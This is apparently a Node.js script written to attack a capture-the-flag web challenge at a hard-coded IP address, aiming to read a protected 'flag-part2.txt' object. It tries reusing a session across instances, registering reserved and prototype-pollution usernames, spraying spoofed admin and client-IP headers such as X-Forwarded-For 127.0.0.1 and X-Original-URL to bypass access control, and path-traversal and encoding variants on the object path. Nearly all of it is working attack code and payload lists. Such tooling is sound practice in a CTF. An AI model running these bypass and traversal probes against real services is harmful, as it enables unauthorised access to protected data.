import http from 'node:http';

const HOST = '110.42.47.164';

function call(port, path, { method = 'GET', body = null, sid = null, headers = {} } = {}) {
  return new Promise((resolve) => {
    const h = { ...headers };
    if (body) { h['Content-Type'] = 'application/json'; h['Content-Length'] = Buffer.byteLength(body); }
    if (sid) h['Cookie'] = 'sid=' + sid;
    const r = http.request({ host: HOST, port, path, method, headers: h, timeout: 6000 }, (res) => {
      let d = '';
      res.setEncoding('utf8');
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, text: d, headers: res.headers }));
    });
    r.on('timeout', () => { r.destroy(); resolve({ status: 'to', text: '' }); });
    r.on('error', (e) => resolve({ status: 'err' + e.code, text: '' }));
    if (body) r.write(body);
    r.end();
  });
}

const uniq = 'xq' + Date.now().toString(36);
console.log('=== 1. cross-instance shared state, name =', uniq);
const a = await call(32073, '/api/register', { method: 'POST', body: JSON.stringify({ username: uniq, password: 'Passw0rd!' }) });
console.log('  32073 register:', a.status, a.text.slice(0, 60));
const b = await call(32074, '/api/register', { method: 'POST', body: JSON.stringify({ username: uniq, password: 'Passw0rd!' }) });
console.log('  32074 register same name:', b.status, b.text.slice(0, 60));
const c = await call(32074, '/api/login', { method: 'POST', body: JSON.stringify({ username: uniq, password: 'Passw0rd!' }) });
console.log('  32074 login same cred:', c.status, c.text.slice(0, 60));

const m73 = /sid=([0-9a-f]{32})/.exec(a.headers['set-cookie'] || '');
if (m73) {
  const cross = await call(32074, '/api/me', { sid: m73[1] });
  console.log('  32073 sid used on 32074 /api/me:', cross.status, cross.text.slice(0, 60));
  const crossCos = await call(32074, '/cos/blog-assets-1250000000/flag-part2.txt', { sid: m73[1] });
  console.log('  32073 sid used on 32074 /cos:', crossCos.status);
}

console.log('\n=== 2. reserved-name matrix on 32074 (vs 32073 known)');
const names = ['admin', 'administrator', 'root', 'Admin', 'ADMIN', 'coinsheep', 'isctf', 'owner', 'webmaster', 'master',
  '__proto__', 'constructor', 'prototype', 'toString', 'then', 'length', 'name', 'call', 'fs', 'os', 'role', 'zzfreshname'];
for (const n of names) {
  const r73 = await call(32073, '/api/register', { method: 'POST', body: JSON.stringify({ username: n, password: 'q' }) });
  const r74 = await call(32074, '/api/register', { method: 'POST', body: JSON.stringify({ username: n, password: 'q' }) });
  const s73 = typeof r73.status === 'number' ? r73.status : r73.status;
  const s74 = typeof r74.status === 'number' ? r74.status : r74.status;
  const flag = s73 !== s74 ? '  <<< DIFF' : '';
  console.log(`  ${n.padEnd(16)} 32073=${s73} 32074=${s74}${flag}`);
}

console.log('\n=== 3. /cos custom admin headers on 32073');
const hdrs = [
  ['X-Admin-Key', 'admin'], ['X-Admin-Token', 'admin'], ['X-Api-Key', 'admin'], ['X-Access-Key', 'admin'],
  ['X-Cos-Admin', 'true'], ['X-Cos-Role', 'admin'], ['X-Site-Admin', 'true'], ['X-Is-Admin', 'true'],
  ['Admin', 'true'], ['X-Internal', 'true'], ['X-Internal-Request', 'true'], ['X-Forwarded-For', '127.0.0.1'],
  ['X-Real-IP', '127.0.0.1'], ['X-Client-IP', '127.0.0.1'], ['CF-Connecting-IP', '127.0.0.1'],
  ['X-Originating-IP', '127.0.0.1'], ['True-Client-IP', '127.0.0.1'], ['X-Forwarded-Host', 'localhost'],
  ['X-Original-URL', '/cos/blog-assets-1250000000/flag-part2.txt'], ['X-Rewrite-URL', '/cos/blog-assets-1250000000/flag-part2.txt'],
];
for (const [k, v] of hdrs) {
  const r = await call(32073, '/cos/blog-assets-1250000000/flag-part2.txt', { headers: { [k]: v } });
  console.log(`  ${k}: ${v}`.padEnd(56), r.status, r.text.length);
}

console.log('\n=== 4. /cos key edge cases');
const paths = [
  '/cos/blog-assets-1250000000/',
  '/cos/blog-assets-1250000000',
  '/cos/blog-assets-1250000000//',
  '/cos/blog-assets-1250000000/flag-part2.txt/',
  '/cos/blog-assets-1250000000/flag-part2.txt/.',
  '/cos/blog-assets-1250000000/./flag-part2.txt',
  '/cos/blog-assets-1250000000/%2e/flag-part2.txt',
  '/cos/blog-assets-1250000000/flag-part2.txt%20',
  '/cos/blog-assets-1250000000/flag%2dpart2.txt',
  '/cos/blog-assets-1250000000/../blog-assets-1250000000/flag-part2.txt',
];
for (const p of paths) {
  const r = await call(32073, p);
  const code = /<Code>(.*?)<\/Code>/.exec(r.text);
  console.log('  ' + p.padEnd(62), r.status, code ? code[1] : r.text.slice(0, 20).replace(/\n/g, ' '));
}
